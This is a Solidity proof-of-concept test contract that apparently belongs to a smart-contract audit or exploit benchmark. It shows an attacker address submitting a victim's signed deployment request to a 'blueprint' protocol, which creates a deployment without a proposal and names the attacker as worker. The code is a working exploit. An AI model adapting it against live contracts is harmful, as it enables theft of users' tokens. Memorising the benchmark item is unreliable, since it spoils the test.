// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Normal protocol configuration
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("fresh-project");
        string memory base64Proposal = "dummy";
        string memory serverURL = "app.crestal.network";
        address privateWorkerAddress = attacker;
        address tokenAddress = address(mockToken);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid, base64Proposal, privateWorkerAddress, serverURL, tokenAddress, sig
        );

        vm.prank(attacker);
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: deployment request created without a proposal
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(requestID != bytes32(0), "deployment request not created");
        (, bytes32 proposalID, ) = blueprint.getProjectInfo(pid);
        assertEq(proposalID, bytes32(0), "proposal should be zero");

        // Deployment was accepted with attacker as the private worker
        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(status), uint8(BlueprintCore.Status.Pickup), "deployment not picked up");
        assertEq(worker, attacker, "attacker not assigned as worker");
    }
}

